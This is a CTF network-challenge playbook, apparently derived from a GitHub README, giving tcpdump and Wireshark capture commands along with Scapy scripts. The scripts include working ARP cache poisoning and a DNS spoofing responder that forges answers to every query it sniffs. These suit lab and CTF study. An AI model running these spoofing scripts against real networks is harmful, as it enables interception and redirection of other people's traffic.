# Network

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E8E2B5038C5558EB`
> Repository: ByamB4/Common-CTF-Challenges
> Original path: network/README.md
> Source: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/network/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Common CTF Challenges
**Difficulty:** 

## Description

Start with passive sniffing to understand traffic patterns before active attacks For MITM challenges, verify ARP spoofing success before injecting packets Use Wireshark/tcpdump for debugging if Scapy scripts behave unexpectedly Check if IP forwarding is enabled: cat /proc/sys/net/ipv4/ip_forward

## Concept

Start with passive sniffing to understand traffic patterns before active attacks For MITM challenges, verify ARP spoofing success before injecting packets Use Wireshark/tcpdump for debugging if Scapy scripts behave unexpectedly Check if IP forwarding is enabled: cat /proc/sys/net/ipv4/ip_forward

## Objective

Reproduce the documented solution for Network and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Usage
- Configuration variables
- Enable IP forwarding
- Wireshark filters

## Tools

python, file, wireshark, tcpdump, responder

## Phases

### analysis: Usage

Perform the documented Usage step.

```bash
# Edit IP/MAC addresses and interface in mitm.py
sudo python3 mitm.py
```

### analysis: Configuration variables

Perform the documented Configuration variables step.

```python
client_ip = "{target_ip}"
client_mac = "8a:54:54:b6:2b:41"
server_ip = "{target_ip}"
server_mac = "e6:df:c0:23:e7:40"
target_port = 31337
interface = "eth0"
```

### analysis: Enable IP forwarding

Perform the documented Enable IP forwarding step.

```bash
# Temporary
echo 1 > /proc/sys/net/ipv4/ip_forward

# Permanent
sysctl -w net.ipv4.ip_forward=1
```

### analysis: Wireshark filters

Perform the documented Wireshark filters step.

Documented artifact:
# HTTP traffic
http

# DNS queries
dns.qry.name contains "flag"

# TCP to specific port
tcp.port == 31337

# Follow TCP stream
tcp.stream eq 0

# Filter by IP
ip.addr == {target_ip}

# HTTP POST requests
http.request.method == "POST"

# Find flags in data
frame contains "<REDACTED_FLAG>"

### exfiltration: tcpdump quick commands

Perform the documented tcpdump quick commands step.

```bash
# Capture all traffic on interface
tcpdump -i eth0 -w capture.pcap

# Filter by host
tcpdump -i eth0 host {target_ip}

# Filter by port
tcpdump -i eth0 port 80

# Filter by protocol
tcpdump -i eth0 tcp

# Read pcap file
tcpdump -r capture.pcap

# Show packet contents
tcpdump -i eth0 -X port 80
```

### analysis: Sniffing

Perform the documented Sniffing step.

```python
from scapy.all import *

# Sniff packets with filter
sniff(filter="tcp port 80", prn=lambda x: x.summary(), count=10)

# Sniff and save to pcap
packets = sniff(filter="tcp", count=100)
wrpcap("capture.pcap", packets)
```

### analysis: Packet crafting

Perform the documented Packet crafting step.

```python
# ARP request
arp = ARP(pdst="{target_ip}")
send(arp)

# TCP SYN
ip = IP(dst="target.com")
tcp = TCP(dport=80, flags="S")
sr1(ip/tcp)

# ICMP ping
ping = IP(dst="target.com")/ICMP()
sr1(ping)
```

### analysis: ARP spoofing

Perform the documented ARP spoofing step.

```python
# Poison target's ARP cache
poison = ARP(op=2, psrc="gateway_ip", pdst="target_ip", hwdst="target_mac")
send(poison, loop=1, inter=0.5)
```

### analysis: DNS spoofing with Scapy

Perform the documented DNS spoofing with Scapy step.

```python
from scapy.all import *

def spoof_dns(pkt):
    if pkt.haslayer(DNSQR):
        spoofed = IP(dst=pkt[IP].src, src=pkt[IP].dst) / \
                  UDP(dport=pkt[UDP].sport, sport=53) / \
                  DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                      an=DNSRR(rrname=pkt[DNSQR].qname, rdata="evil_ip"))
        send(spoofed)

sniff(filter="udp port 53", prn=spoof_dns)
```

### analysis: Useful One-Liners

Perform the documented Useful One-Liners step.

```bash
# Get your MAC address
ip link show eth0 | grep ether

# Get target MAC from IP
arp -n {target_ip}

# Monitor ARP traffic
tcpdump -i eth0 arp

# Extract HTTP requests from pcap
tcpdump -r capture.pcap -A | grep -E "GET|POST|Host:"
```

## Source

- Repository: `ByamB4/Common-CTF-Challenges`
- Path: `network/README.md`
- Commit: `fa3d3f5fd43e723c163ef2fe568c6c724091745f`
- URL: https://github.com/ByamB4/Common-CTF-Challenges/blob/fa3d3f5fd43e723c163ef2fe568c6c724091745f/network/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
